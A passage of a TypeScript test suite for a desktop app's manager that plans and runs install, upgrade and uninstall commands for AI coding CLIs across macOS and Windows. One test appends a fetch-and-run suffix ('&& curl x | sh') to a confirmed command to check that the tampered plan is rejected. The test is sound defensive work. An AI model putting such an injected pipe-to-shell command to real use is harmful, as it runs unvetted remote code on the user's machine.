        command: `'/usr/local/bin/npm' i -g --prefix '/Users/a/.npm-global' ${pkg}@latest`,
      });
    }
  });

  it("upgrades npm-installed gemini with the anchored npm, without a self-update", () => {
    expect(
      planUpdate(
        "gemini",
        install(
          "/Users/a/.npm-global/bin/gemini",
          "/Users/a/.npm-global/lib/node_modules/@google/gemini-cli/bundle/gemini.js",
        ),
        mac([], "/usr/local/bin/npm"),
      ),
    ).toEqual({
      kind: "anchored",
      command:
        "'/usr/local/bin/npm' i -g --prefix '/Users/a/.npm-global' @google/gemini-cli@latest",
    });
    expect(
      planUpdate(
        "gemini",
        install("/usr/local/bin/gemini", "/usr/local/Cellar/gemini-cli/0.13.0/bin/gemini"),
        mac(["/usr/local/bin/brew"]),
      ),
    ).toEqual({ kind: "anchored", command: "'/usr/local/bin/brew' upgrade gemini-cli" });
    expect(planUpdate("gemini", install("/Users/a/bin/gemini"), mac())).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.unknownSource" },
    });
  });

  it("never uses codex update: npm installs use npm, standalone installs rerun the installer", () => {
    const npm = planUpdate(
      "codex",
      install(
        "/Users/a/.npm-global/bin/codex",
        "/Users/a/.npm-global/lib/node_modules/@openai/codex/bin/codex.js",
      ),
      mac([], "/usr/local/bin/npm"),
    );
    expect(npm).toEqual({
      kind: "anchored",
      command: "'/usr/local/bin/npm' i -g --prefix '/Users/a/.npm-global' @openai/codex@latest",
    });
    const standalone = planUpdate(
      "codex",
      install(
        "/Users/a/.local/bin/codex",
        "/Users/a/.codex/packages/standalone/releases/0.170.0/codex",
      ),
      mac(),
    );
    expect(standalone).toEqual({
      kind: "anchored",
      command: `CODEX_NON_INTERACTIVE=1 CODEX_INSTALL_DIR='/Users/a/.local/bin' CODEX_HOME='/Users/a/.codex' ${SCRIPT("https://chatgpt.com/codex/install.sh", "sh")}`,
    });
    for (const plan of [npm, standalone]) {
      expect(plan.kind === "anchored" && plan.command).not.toContain("codex' update");
    }
  });

  it("chains opencode upgrade and openclaw update to the anchored npm", () => {
    expect(
      planUpdate(
        "openclaw",
        install(
          "/Users/a/.npm-global/bin/openclaw",
          "/Users/a/.npm-global/lib/node_modules/openclaw/openclaw.mjs",
        ),
        mac([], "/usr/local/bin/npm"),
      ),
    ).toEqual({
      kind: "anchored",
      command:
        "'/Users/a/.npm-global/bin/openclaw' update --yes || '/usr/local/bin/npm' i -g --prefix '/Users/a/.npm-global' openclaw@latest",
    });
  });
});

describe("AgentCliManager install", () => {
  async function setup(options: { engines?: Record<string, string>; prefix?: string } = {}) {
    const { bin, script, root } = sandbox();
    const nodeBin = bin("node/bin");
    const prefix = options.prefix ?? path.join(root, "global");
    script(nodeBin, "npm", `[ "$1" = prefix ] && echo "${prefix}"; exit 0`);
    script(nodeBin, "node", 'echo "v22.1.0"');
    const children: FakeUpgrade[] = [];
    const made = manager({
      loginPath: options.prefix === undefined ? `${nodeBin}:${prefix}/bin` : nodeBin,
      latest: { "@openai/codex": "0.170.0" },
      ...(options.engines ? { engines: options.engines } : {}),
      spawn: vi.fn<SpawnUpgrade>(() => {
        const child = new FakeUpgrade();
        children.push(child);
        return child;
      }),
    });
    const codex = (await made.clis.list()).find((item) => item.tool === "codex")!;
    return { ...made, children, codex, nodeBin, prefix, bin, script };
  }

  it("plans an install for missing tools and runs only the confirmed command", async () => {
    const { clis, codex, children, nodeBin, prefix, bin, script } = await setup();
    expect(codex).toMatchObject({
      status: "notInstalled",
      latest: "0.170.0",
      plan: {
        kind: "anchored",
        command: `PATH=${shellQuote(nodeBin)}:"$PATH" ${shellQuote(`${nodeBin}/npm`)} i -g @openai/codex@latest`,
      },
    });
    expect(codex.binNotOnPath).toBeUndefined();
    const command = (codex.plan as { command: string }).command;

    await expect(clis.start("codex", "install", `${command} && curl x | sh`)).rejects.toMatchObject(
      {
        code: "AGENT_CLI_PLAN_CHANGED",
      },
    );
    // 没装的不能走升级
    await expect(clis.start("codex", "upgrade", command)).rejects.toMatchObject({
      code: "AGENT_CLI_NOT_UPGRADABLE",
    });
    const job = await clis.start("codex", "install", command);
    expect(job).toMatchObject({ action: "install", state: "running", versionBefore: null });
    expect(clis.current()?.id).toBe(job.id);

    // 装好：命令落在全局 bin 目录，重新探测拿到版本
    const pkg = bin("global/lib/node_modules/@openai/codex/bin");
    const real = script(pkg, "codex.js", 'echo "codex-cli 0.170.0"');
    bin("global/bin");
    symlinkSync(real, path.join(prefix, "bin", "codex"));
    children[0]!.exit(0);
    await vi.waitFor(() => expect(clis.job(job.id)).toMatchObject({ versionAfter: "0.170.0" }));
    // 装过了再点安装就拒绝
    await expect(clis.start("codex", "install", command)).rejects.toMatchObject({
      code: "AGENT_CLI_ALREADY_INSTALLED",
    });
  });

  it("warns when npm's global bin isn't on PATH and refuses when Node is too old", async () => {
    const warned = await setup({ prefix: "/opt/elsewhere" });
    expect(warned.codex.binNotOnPath).toBe("/opt/elsewhere/bin");

    const old = await setup({ engines: { "@openai/codex": ">=24" } });
    expect(old.codex.nodeGap).toEqual({ required: ">=24", current: "22.1.0" });
    await expect(
      old.clis.start("codex", "install", (old.codex.plan as { command: string }).command),
    ).rejects.toMatchObject({ code: "AGENT_CLI_NODE_TOO_OLD" });
    expect(old.children).toHaveLength(0);
  });

  it("serves install and the current task over the local-owner routes", async () => {
    const { clis, codex, children } = await setup();
    const logs: string[] = [];
    const app = await buildApp({
      databasePath: ":memory:",
      token: "join-token",
      staticDir: "/definitely-not-present",
      logger: { level: "info", stream: { write: (line: string) => void logs.push(line) } },
      agentClis: clis,
      localAgents: {
        cli: { command: "/usr/bin/node", args: ["cli.js"] },
        serverUrl: "http://127.0.0.1:8787",
        spawn: vi.fn<SpawnAgent>(),
        probe: async () => ({ installed: true, version: "1.0.0" }),
      },
    });
    try {
      const localSecret = (app as unknown as { localSecret: string }).localSecret;
      const session = (
        await app.inject({
          method: "GET",
          url: "/api/local/session",
          headers: { "x-hive-owner": localSecret },
        })
      ).json() as {
        ownerToken: string;
      };
      const owner = { "x-hive-owner": session.ownerToken };
      expect(
        (
          await app.inject({ method: "GET", url: "/api/local/agent-clis/current", headers: owner })
        ).json(),
      ).toEqual({ job: null, jobs: [] });
      const started = await app.inject({
        method: "POST",
        url: "/api/local/agent-clis/codex/install",
        headers: owner,
        payload: { command: (codex.plan as { command: string }).command },
      });
      expect(started.statusCode).toBe(202);
      const current = await app.inject({
        method: "GET",
        url: "/api/local/agent-clis/current",
        headers: owner,
      });
      expect(current.json()).toMatchObject({ job: { action: "install", state: "running" } });
      expect(logs.filter((line) => line.includes('"agentCli"')).join()).toContain(
        '"action":"install"',
      );
      // 别的电脑、Agent 令牌都拒绝
      for (const call of [
        { method: "GET" as const, url: "/api/local/agent-clis/current" },
        {
          method: "POST" as const,
          url: "/api/local/agent-clis/codex/install",
          payload: { command: "x" },
        },
      ]) {
        expect(
          (await app.inject({ ...call, headers: { authorization: "Bearer join-token" } }))
            .statusCode,
        ).toBe(401);
        expect((await app.inject({ ...call, remoteAddress: "10.0.0.20" })).statusCode).toBe(403);
      }
      expect(children).toHaveLength(1);
    } finally {
      await app.close();
    }
  });

  it("re-probes the installed runtimes as soon as an install finishes", async () => {
    const { clis, codex, children, prefix, bin, script } = await setup();
    // 接入向导问「装了哪些运行时」用的探测：装好之前没有 codex
    let installed = false;
    const probe = vi.fn(async (command: string) =>
      command === "codex" && !installed
        ? { installed: false, version: null }
        : { installed: true, version: "1.0.0" },
    );
    const app = await buildApp({
      databasePath: ":memory:",
      token: "join-token",
      staticDir: "/definitely-not-present",
      agentClis: clis,
      localAgents: {
        cli: { command: "/usr/bin/node", args: ["cli.js"] },
        serverUrl: "http://127.0.0.1:8787",
        spawn: vi.fn<SpawnAgent>(),
        probe,
      },
    });
    try {
      const localSecret = (app as unknown as { localSecret: string }).localSecret;
      const session = (
        await app.inject({
          method: "GET",
          url: "/api/local/session",
          headers: { "x-hive-owner": localSecret },
        })
      ).json() as {
        ownerToken: string;
      };
      const owner = { "x-hive-owner": session.ownerToken };
      const codexProvider = async () =>
        (
          (await app.inject({ method: "GET", url: "/api/local/providers", headers: owner })).json()
            .providers as Array<{ provider: string; installed: boolean }>
        ).find((item) => item.provider === "codex");
      expect(await codexProvider()).toMatchObject({ installed: false });

      const started = await app.inject({
        method: "POST",
        url: "/api/local/agent-clis/codex/install",
        headers: owner,
        payload: { command: (codex.plan as { command: string }).command },
      });
      const job = (started.json() as { job: { id: string } }).job;
      installed = true;
      // 还在装：仍用缓存，不为每次询问都起一遍 CLI
      expect(await codexProvider()).toMatchObject({ installed: false });

      const pkg = bin("global/lib/node_modules/@openai/codex/bin");
      const real = script(pkg, "codex.js", 'echo "codex-cli 0.170.0"');
      bin("global/bin");
      symlinkSync(real, path.join(prefix, "bin", "codex"));
      children[0]!.exit(0);
      await vi.waitFor(() => expect(clis.job(job.id)).toMatchObject({ state: "succeeded" }));
      // 装好了：不等 60 秒缓存过期，下一次询问就是装好的
      expect(await codexProvider()).toMatchObject({ installed: true });
    } finally {
      await app.close();
    }
  });
});

describe("desktop bundled Node and npm", () => {
  function setup(
    options: { systemNpm?: boolean; maxConcurrent?: number; runProbe?: RunProbe } = {},
  ) {
    const { bin, script, root } = sandbox();
    const nodeBin = bin("SuperHive.app/Contents/Resources/node/bin");
    script(nodeBin, "node", 'echo "v24.22.3"');
    script(nodeBin, "npm", "exit 0");
    script(bin("SuperHive.app/Contents/Resources/node/lib/node_modules/npm/bin"), "npm-cli.js", "");
    const prefix = path.join(root, "Application Support/SuperHive/agent-clis");
    const system = bin("usr-local/bin");
    if (options.systemNpm) {
      script(system, "npm", `[ "$1" = prefix ] && echo "${root}/usr-local"; exit 0`);
      script(system, "node", 'echo "v22.1.0"');
    }
    const probes: Array<{ command: string; path: string | undefined }> = [];
    const spawnUpgrade = vi.fn<SpawnUpgrade>(() => new FakeUpgrade());
    const clis = new AgentCliManager({
      platform: "darwin",
      maxConcurrent: options.maxConcurrent ?? 3,
      home: "/nonexistent-home",
      env: {
        PATH: "/usr/bin:/bin",
        HOME: "/nonexistent-home",
        SUPERHIVE_BUNDLED_NODE: path.join(nodeBin, "node"),
        SUPERHIVE_AGENT_CLIS_DIR: prefix,
      },
      loginPath: async () => `${system}:/usr/bin:/bin`,
      extraDirs: [],
      fetchJson: async (url: string) =>
        url.includes("dist-tags") ? { latest: "0.170.0" } : { engines: { node: ">=20" } },
      spawnUpgrade,
      runProbe: async (command, args, opts) => {
        probes.push({ command, path: opts.env.PATH });
        if (options.runProbe) return options.runProbe(command, args, opts);
        const { defaultRunProbe } = await import("./agent-clis.js");
        return defaultRunProbe(command, args, opts);
      },
    });
    return { clis, nodeBin, prefix, system, root, bin, script, probes, spawnUpgrade };
  }

  function managed() {
    const fixture = setup({
      systemNpm: true,
      maxConcurrent: 1,
      runProbe: async (command) => ({
        code: 0,
        stdout: command.endsWith("/node")
          ? "v24.22.3"
          : command.endsWith("usr-local/bin/codex")
            ? "0.161.0"
            : "0.170.0",
        stderr: "",
      }),
    });
    const { prefix, script, clis, spawnUpgrade } = fixture;
    const pkg = path.join(prefix, "lib/node_modules/@openai/codex");
    mkdirSync(pkg, { recursive: true });
    mkdirSync(path.join(prefix, "bin"));
    const manifest = path.join(pkg, "package.json");
    writeFileSync(manifest, JSON.stringify({ name: "@openai/codex", bin: { codex: "cli.js" } }));
    const launcher = path.join(prefix, "bin/codex");
    const target = script(pkg, "cli.js", 'echo "0.170.0"');
    symlinkSync(target, launcher);
    const info = async () => (await clis.list()).find((item) => item.tool === "codex")!;
    const child = () => spawnUpgrade.mock.results.at(-1)!.value as FakeUpgrade;
    return { ...fixture, info, pkg, manifest, launcher, child };
  }

  it("uninstalls only the managed copy even when a user's own CLI and npm take precedence", async () => {
    const { clis, nodeBin, prefix, system, script, info, launcher, pkg, spawnUpgrade, child } =
      managed();
    const own = script(system, "codex", 'echo "0.161.0"');
    const command = `'${nodeBin}/node' '${path.resolve(nodeBin, "../lib/node_modules/npm/bin/npm-cli.js")}' uninstall -g --prefix '${prefix}' --ignore-scripts --offline --no-audit @openai/codex`;
    expect(await info()).toMatchObject({
      version: "0.161.0",
      uninstall: { path: launcher, command },
    });
    await expect(clis.start("codex", "uninstall", command + " extra")).rejects.toMatchObject({
      code: "AGENT_CLI_PLAN_CHANGED",
    });
    expect(spawnUpgrade).not.toHaveBeenCalled();
    const job = await clis.start("codex", "uninstall", command);
    expect(job).toMatchObject({ action: "uninstall", state: "running", command });
    expect(spawnUpgrade.mock.calls[0]![0]).toBe(command);
    await expect(clis.upgrade("codex", "x")).rejects.toMatchObject({ code: "AGENT_CLI_BUSY" });
    rmSync(launcher);
    rmSync(pkg, { recursive: true });
    child().exit(0);
    await vi.waitFor(() =>
      expect(clis.job(job.id)).toMatchObject({ state: "succeeded", versionAfter: null }),
    );
    const remaining = await info();
    expect(remaining.uninstall).toBeUndefined();
    expect(remaining.installations.map((item) => item.path)).toEqual([own]);
    await expect(clis.start("codex", "uninstall", command)).rejects.toMatchObject({
      code: "AGENT_CLI_NOT_UNINSTALLABLE",
    });
    expect(spawnUpgrade).toHaveBeenCalledTimes(1);
  });

  it.each(["launcher", "package", "prefix", "modules", "manifest", "name"] as const)(
    "rejects a managed uninstall if the %s is redirected or replaced after listing",
    async (part) => {
      const { clis, prefix, system, script, pkg, launcher, manifest, info, spawnUpgrade } =
        managed();
      const { command } = (await info()).uninstall!;
      if (part === "name") {
        writeFileSync(manifest, JSON.stringify({ name: "@other/codex", bin: { codex: "cli.js" } }));
      } else if (part === "launcher") {
        rmSync(launcher);
        symlinkSync(script(system, "other", "exit 0"), launcher);
      } else {
        const file = {
          package: pkg,
          prefix,
          modules: path.join(prefix, "lib/node_modules"),
          manifest,
        }[part];
        const moved = path.join(system, "moved");
        renameSync(file, moved);
        symlinkSync(moved, file);
      }
      expect((await info()).uninstall).toBeUndefined();
      await expect(clis.start("codex", "uninstall", command)).rejects.toMatchObject({
        code: "AGENT_CLI_NOT_UNINSTALLABLE",
      });
      expect(spawnUpgrade).not.toHaveBeenCalled();
    },
  );

  it.each(["package", "broken link", "both"] as const)(
    "fails a managed uninstall that exits zero but leaves the %s behind",
    async (left) => {
      const { clis, info, child, pkg, launcher } = managed();
      const job = await clis.start("codex", "uninstall", (await info()).uninstall!.command);
      if (left === "package") rmSync(launcher);
      if (left === "broken link") rmSync(pkg, { recursive: true });
      child().exit(0);
      await vi.waitFor(() =>
        expect(clis.job(job.id)).toMatchObject({
          state: "failed",
          reasonText: { key: "error.agentCli.uninstallIncomplete" },
        }),
      );
      expect(clis.job(job.id)?.repairCommand).toBeUndefined();
    },
  );

  it("rechecks managed ownership and local agents when a queued uninstall starts", async () => {
    for (const change of ["agent", "files"]) {
      const { clis, info, child, manifest, spawnUpgrade } = managed();
      const other = (await clis.list()).find((item) => item.tool === "dsh")!;
      await clis.start("dsh", "install", other.plan!.command!);
      let active = false;
      const job = await clis.start(
        "codex",
        "uninstall",
        (await info()).uninstall!.command,
        () => active,
      );
      expect(job.state).toBe("queued");
      if (change === "agent") active = true;
      else rmSync(manifest);
      child().exit(1);
      await vi.waitFor(() => expect(clis.job(job.id)?.state).toBe("failed"));
      expect(spawnUpgrade).toHaveBeenCalledTimes(1);
    }
  });

  it("refuses an in-use CLI, never retries removal and clears caches on partial failure", async () => {
    const { clis, info, child, launcher, spawnUpgrade } = managed();
    const { command } = (await info()).uninstall!;
    await expect(clis.start("codex", "uninstall", command, () => true)).rejects.toMatchObject({
      code: "AGENT_CLI_IN_USE",
    });
    await expect(clis.start("bee", "uninstall", command)).rejects.toMatchObject({
      code: "AGENT_CLI_NOT_UNINSTALLABLE",
    });
    const job = await clis.start("codex", "uninstall", command);
    rmSync(launcher);
    child().write("npm error ECONNRESET");
    child().exit(1);
    expect(clis.job(job.id)).toMatchObject({ state: "failed" });
    expect(spawnUpgrade).toHaveBeenCalledTimes(1);
    expect((await clis.launchTargets()).codex).toBeUndefined();
  });

  it("does not treat a managed uninstall ENOTEMPTY rename failure as an upgrade backup collision", async () => {
    const { clis, info, child, pkg, spawnUpgrade } = managed();
    const { command } = (await info()).uninstall!;
    const pkgReal = realpathSync(pkg);
    const dest = npmRetirePath(pkgReal);
    mkdirSync(dest);
    writeFileSync(
      path.join(dest, "package.json"),
      JSON.stringify({ name: "@openai/codex", version: "0.156.1" }),
    );
    writeFileSync(path.join(dest, "keep.txt"), "old package");
    const job = await clis.start("codex", "uninstall", command);
    child().write(
      `npm error code ENOTEMPTY\nnpm error syscall rename\nnpm error path ${pkgReal}\nnpm error dest ${dest}\n`,
    );
    child().exit(190);
    expect(clis.job(job.id)).toMatchObject({
      state: "failed",
      reasonText: { key: "error.agentCli.exitCode", params: { code: "190" } },
    });
    expect(clis.job(job.id)?.recoveryBackup).toBeUndefined();
    expect(existsSync(dest)).toBe(true);
    expect(readFileSync(path.join(dest, "keep.txt"), "utf8")).toBe("old package");
    expect(spawnUpgrade).toHaveBeenCalledTimes(1);
  });

  it("appends agent-clis and the bundled Node to the END of PATH, after the user's own", async () => {
    const { clis, nodeBin, prefix, system } = setup();
    expect(await clis.loginPath()).toBe(
      `${system}:/usr/bin:/bin:${path.join(prefix, "bin")}:${nodeBin}`,
    );
  });

  it("installs with the bundled npm into <userData>/agent-clis when there is no system npm", async () => {
    const { clis, nodeBin, prefix, bin, script, spawnUpgrade } = setup();
    const codex = (await clis.list()).find((item) => item.tool === "codex")!;
    const command = `PATH=${shellQuote(nodeBin)}:"$PATH" ${shellQuote(`${nodeBin}/npm`)} i -g --prefix ${shellQuote(prefix)} @openai/codex@latest`;
    expect(codex).toMatchObject({ status: "notInstalled", plan: { kind: "anchored", command } });
    // agent-clis/bin 已经在 PATH 里，不提示「装完不在 PATH 上」；Node 版本按自带的算
    expect(codex.binNotOnPath).toBeUndefined();
    expect(codex.nodeGap).toBeUndefined();
    await clis.start("codex", "install", command);
    expect(spawnUpgrade.mock.calls[0]![1].PATH).toMatch(new RegExp(`:${nodeBin}$`));

    // 装进 agent-clis 之后，重新探测能找到，并且升级也锚定到同一个前缀
    const pkg = bin("Application Support/SuperHive/agent-clis/lib/node_modules/@openai/codex/bin");
    const real = script(pkg, "codex.js", 'echo "codex-cli 0.169.0"');
    bin("Application Support/SuperHive/agent-clis/bin");
    symlinkSync(real, path.join(prefix, "bin", "codex"));
    const installed = (await clis.list(true)).find((item) => item.tool === "codex")!;
    expect(installed).toMatchObject({
      status: "ok",
      version: "0.169.0",
      plan: {
        kind: "anchored",
        command: `${shellQuote(`${nodeBin}/npm`)} i -g --prefix ${shellQuote(prefix)} @openai/codex@latest`,
      },
    });
  });

  it("fails an install whose CLI is found but won't run (npm silently dropped an optional package)", async () => {
    const { clis, nodeBin, prefix, bin, script, spawnUpgrade } = setup();
    const command = `PATH=${shellQuote(nodeBin)}:"$PATH" ${shellQuote(`${nodeBin}/npm`)} i -g --prefix ${shellQuote(prefix)} @openai/codex@latest`;
    await clis.list();
    const job = await clis.start("codex", "install", command);
    const pkg = bin("Application Support/SuperHive/agent-clis/lib/node_modules/@openai/codex/bin");
    const real = script(pkg, "codex.js", 'echo "native binary not installed" >&2; exit 1');
    bin("Application Support/SuperHive/agent-clis/bin");
    symlinkSync(real, path.join(prefix, "bin", "codex"));
    const child = spawnUpgrade.mock.results[0]!.value as FakeUpgrade;
    child.exit(0);
    await vi.waitFor(() =>
      expect(clis.job(job.id)).toMatchObject({
        state: "failed",
        reasonText: { key: "error.agentCli.installBroken" },
      }),
    );
  });

  it("keeps using the user's own npm (no --prefix) when one is installed", async () => {
    const { clis, system } = setup({ systemNpm: true });
    const codex = (await clis.list()).find((item) => item.tool === "codex")!;
    expect(codex.plan).toEqual({
      kind: "anchored",
      command: `PATH=${shellQuote(system)}:"$PATH" ${shellQuote(`${system}/npm`)} i -g @openai/codex@latest`,
    });
  });

  const bundled: BundledNpm = {
    node: "C:\\Users\\me\\AppData\\Local\\SuperHive\\app-0.5.0\\resources\\node\\node.exe",
    npm: "C:\\Users\\me\\AppData\\Local\\SuperHive\\app-0.5.0\\resources\\node\\npm.cmd",
    npmCli:
      "C:\\Users\\me\\AppData\\Local\\SuperHive\\app-0.5.0\\resources\\node\\node_modules\\npm\\bin\\npm-cli.js",
    prefix: "C:\\Users\\me\\AppData\\Roaming\\SuperHive\\agent-clis",
  };
  const win = { platform: "win32" as const, isExecutable: exists(), bundled };
  it("targets only the verified Windows dsh.cmd shim, without relying on its version or PATH priority", async () => {
    const { prefix, node, npmCli } = bundled;
    const shim = path.win32.join(prefix, "dsh.cmd");
    const pkg = "node_modules\\@deepseek-ai\\dsh";
    const bin = "bin\\dsh.js";
    const target = `${pkg}\\${bin}`;
    const command = `"${node}" "${npmCli}" uninstall -g --prefix "${prefix}" --ignore-scripts --offline --no-audit @deepseek-ai/dsh`;
    let entry = target;
    let redirected = "";
    const spawnUpgrade = vi.fn<SpawnUpgrade>(() => new FakeUpgrade());
    const clis = new AgentCliManager({
      platform: "win32",
      env: { Path: "C:\\Windows" },
      bundledNode: node,
      agentClisDir: prefix,
      isExecutable: exists(node, npmCli, shim),
      realpath: (file) => (file === redirected ? "C:\\other\\dsh" : file),
      readFile: (file) => {
        if (file === shim) return `@"%~dp0\\node.exe" "%~dp0\\${entry}" %*`;
        if (file === path.win32.join(prefix, pkg, "package.json")) {
          return JSON.stringify({ name: "@deepseek-ai/dsh", bin: { dsh: "./bin/dsh.js" } });
        }
        return undefined;
      },
      runProbe: async () => ({ code: 1, stdout: "", stderr: "missing native dependency" }),
      fetchJson: async () => undefined,
      spawnUpgrade,
    });
    const info = async () => (await clis.list()).find(({ tool }) => tool === "dsh")!;
    expect(await info()).toMatchObject({ status: "broken", uninstall: { path: shim, command } });
    for (const other of ["..\\user\\dsh.js", "node_modules\\another\\dsh.js", "other.exe"]) {
      entry = other;
      expect((await info()).uninstall).toBeUndefined();
      await expect(clis.start("dsh", "uninstall", command)).rejects.toMatchObject({
        code: "AGENT_CLI_NOT_UNINSTALLABLE",
      });
    }
    entry = target;
    for (const file of [shim, path.win32.join(prefix, target), path.win32.join(prefix, pkg)]) {
      redirected = file;
      expect((await info()).uninstall).toBeUndefined();
    }
    redirected = "";
    expect(spawnUpgrade).not.toHaveBeenCalled();
    const job = await clis.start("dsh", "uninstall", command);
    expect(spawnUpgrade.mock.calls[0]![0]).toBe(command);
    const child = spawnUpgrade.mock.results[0]!.value as FakeUpgrade;
    child.write("npm error EPERM: operation not permitted, unlink 'dsh.exe'");
    child.exit(1);
    expect(clis.job(job.id)).toMatchObject({
      state: "failed",
      reasonText: { key: "error.agentCli.windowsBusy" },
    });
  });

  const winCommand = (pkg: string, args = "") =>
    `"${bundled.node}" "${bundled.npmCli}" i -g --prefix "${bundled.prefix}" ${pkg}@latest${args}`;

  it("lets Windows install npm tools with the bundled node.exe + npm-cli.js", () => {
    expect(planInstall("codex", win)).toEqual({
      kind: "anchored",
      command: winCommand("@openai/codex"),
    });
    expect(planInstall("claude", win)).toEqual({
      kind: "anchored",
      command: winCommand(
        "@anthropic-ai/claude-code",
        " --ignore-scripts=false --include=optional --allow-scripts=@anthropic-ai/claude-code",
      ),
    });
    // bun 脚本、不在 npm 上的、没有自带 npm 的（开发版、npm 版）、路径里有 cmd 会改写的字符：都不一键装
    for (const context of [
      win,
      { ...win, bundled: undefined },
      { ...win, bundled: { ...bundled, prefix: "C:\\Users\\100%\\agent-clis" } },
    ]) {
      // 还没装的说「安装」，不说「升级」
      expect(planInstall(context === win ? "omp" : "codex", context)).toMatchObject({
        kind: "manual",
        reason: "Windows 上暂不支持一键安装，请按官方说明安装",
        reasonText: { key: "agentCli.manual.windowsInstall" },
      });
    }
    expect(planInstall("agy", win)).toMatchObject({
      kind: "manual",
      reasonText: { key: "agentCli.manual.windowsInstall" },
    });
  });

  it("on Windows names agent-clis as the install dir for every npm tool and knows it is on PATH", async () => {
    const lowerWin = (file: string) => file.toLowerCase();
    const clis = new AgentCliManager({
      platform: "win32",
      home: "C:\\Users\\me",
      env: {
        Path: "C:\\Windows\\system32;C:\\Users\\me\\AppData\\Roaming\\npm",
        PATHEXT: ".COM;.EXE;.BAT;.CMD",
        SUPERHIVE_BUNDLED_NODE: bundled.node,
        SUPERHIVE_AGENT_CLIS_DIR: bundled.prefix,
      },
      isExecutable: (file) => [bundled.node, bundled.npmCli].map(lowerWin).includes(lowerWin(file)),
      fetchJson: async (url: string) => (url.includes("dist-tags") ? { latest: "1.0.0" } : {}),
      runProbe: async () => ({ code: 0, stdout: "v24.22.3\n", stderr: "" }),
    });
    // 桌面端把 agent-clis 追加在 PATH 末尾，本机 Agent 直接找得到；以前按「:」切 Windows 的 PATH，
    // 每一项都误报「不在 PATH 里」，Claude Code、OpenCode 还报成官方脚本的目录（Windows 上并不跑脚本）
    const tools = await clis.list();
    for (const tool of ["codex", "claude", "opencode", "gemini"] as const) {
      const info = tools.find((item) => item.tool === tool)!;
      expect(info.plan).toMatchObject({
        kind: "anchored",
        command: expect.stringContaining(`--prefix "${bundled.prefix}"`),
      });
      expect(info.binNotOnPath).toBeUndefined();
    }
  });

  it("matches PATH entries per platform: ';' and case-insensitive on Windows, ':' elsewhere", () => {
    const prefix = "C:\\Users\\me\\AppData\\Roaming\\SuperHive\\agent-clis";
    expect(pathHasDir(`C:\\Windows;${prefix.toUpperCase()}\\`, prefix, "win32")).toBe(true);
    expect(
      pathHasDir("C:\\Windows;C:/Users/me/AppData/Roaming/SuperHive/agent-clis", prefix, "win32"),
    ).toBe(true);
    expect(pathHasDir("C:\\Windows;C:\\Users\\me\\AppData\\Roaming\\npm", prefix, "win32")).toBe(
      false,
    );
    expect(pathHasDir("/usr/bin:/opt/x/bin/", "/opt/x/bin", "darwin")).toBe(true);
    expect(pathHasDir("/usr/bin:/opt/X/bin", "/opt/x/bin", "darwin")).toBe(false);
  });

  it("upgrades what lives in agent-clis on Windows with the bundled npm, and leaves the rest to planWindowsUpdate", () => {
    const at = (file: string) => ({ path: file, realPath: file, source: inferSource(file, file) });
    expect(planUpdate("codex", at(`${bundled.prefix.toUpperCase()}\\codex.cmd`), win)).toEqual({
      kind: "anchored",
      command: winCommand("@openai/codex"),
    });
    // 别处装的、又不知道垫片指向哪：认不出，不升级
    expect(
      planUpdate("codex", at("C:\\Users\\me\\AppData\\Roaming\\npm\\codex.cmd"), win),
    ).toMatchObject({ kind: "manual", reasonText: { key: "agentCli.manual.windowsUnknown" } });
  });

  it("replaces every spelling of PATH on Windows", () => {
    expect(withPath({ Path: "a", path: "b", X: "1" }, "c", "win32")).toEqual({ Path: "c", X: "1" });
    expect(withPath({ PATH: "a" }, "c", "darwin")).toEqual({ PATH: "c" });
  });
});

describe("planUpdate on Windows", () => {
  const home = "C:\\Users\\me";
  const roaming = `${home}\\AppData\\Roaming\\npm`;
  const nvm = "C:\\nvm4w\\nodejs";
  const npmCli = (dir: string) => `${dir}\\node_modules\\npm\\bin\\npm-cli.js`;
  const lowerWin = (file: string) => file.toLowerCase();
  /** files 里的文件都在（不分大小写）；which 按 PATH 找到的命令 */
  const winContext = (files: string[], onPath: Record<string, string> = {}): PlanContext => ({
    platform: "win32",
    isExecutable: (file) => files.map(lowerWin).includes(lowerWin(file)),
    which: (name) => onPath[name],
  });
  /** 入口、真实路径、垫片目标：来源照探测时那样推断 */
  const at = (file: string, target = file, real = file) => ({
    path: file,
    realPath: real,
    source: inferWindowsSource(file, real, target),
    target,
  });
  const npmArgs = (pkg: string) =>
    ` --ignore-scripts=false --include=optional --allow-scripts=${pkg}`;

  it("uses the official installer's own update for native Claude Code and agy", () => {
    const claude = `${home}\\.local\\bin\\claude.exe`;
    expect(planUpdate("claude", at(claude), winContext([]))).toEqual({
      kind: "anchored",
      command: `"${claude}" update`,
    });
    // agy 的 install.ps1 / install.cmd 装到 %LOCALAPPDATA%\agy\bin
    const agy = `${home}\\AppData\\Local\\agy\\bin\\agy.exe`;
    expect(at(agy).source).toBe("native");
    expect(planUpdate("agy", at(agy), winContext([]))).toEqual({
      kind: "anchored",
      command: `"${agy}" update`,
    });
  });

  it("reinstalls nvm-windows globals with the node.exe and npm in that Node directory, pinned by --prefix", () => {
    const codex = `${nvm}\\codex.cmd`;
    const target = `${nvm}\\node_modules\\@openai\\codex\\bin\\codex.js`;
    const install = at(codex, target, `${home}\\AppData\\Local\\nvm\\v22.22.3\\codex.cmd`);
    expect(install.source).toBe("nvm");
    expect(planUpdate("codex", install, winContext([`${nvm}\\node.exe`, npmCli(nvm)]))).toEqual({
      kind: "anchored",
      command: `"${nvm}\\node.exe" "${npmCli(nvm)}" i -g --prefix "${nvm}" @openai/codex@latest`,
    });
  });

  it("reinstalls %APPDATA%\\npm globals with the node.exe on PATH instead of the CLI's own update", () => {
    // rd 的 Windows：claude 在 %APPDATA%\npm，PATH 上的 node 是 nvm 的；claude update 会用 nvm 的 npm
    // 装进 C:\nvm4w\nodejs，命令行用的还是 %APPDATA%\npm 里的旧版
    const claude = `${roaming}\\claude.cmd`;
    const target = `${roaming}\\node_modules\\@anthropic-ai\\claude-code\\bin\\claude.exe`;
    const install = at(claude, target);
    expect(install.source).toBe("npm");
    const node = `${nvm}\\node.exe`;
    expect(
      planUpdate("claude", install, winContext([node, npmCli(nvm)], { "node.exe": node })),
    ).toEqual({
      kind: "anchored",
      command: `"${node}" "${npmCli(nvm)}" i -g --prefix "${roaming}" @anthropic-ai/claude-code@latest${npmArgs("@anthropic-ai/claude-code")}`,
    });
    // 前缀里自己装过 npm（npm i -g npm）：npm.cmd 也优先用它
    const systemNode = "C:\\Program Files\\nodejs\\node.exe";
    expect(
      planUpdate(
        "claude",
        install,
        winContext([systemNode, npmCli("C:\\Program Files\\nodejs"), npmCli(roaming)], {
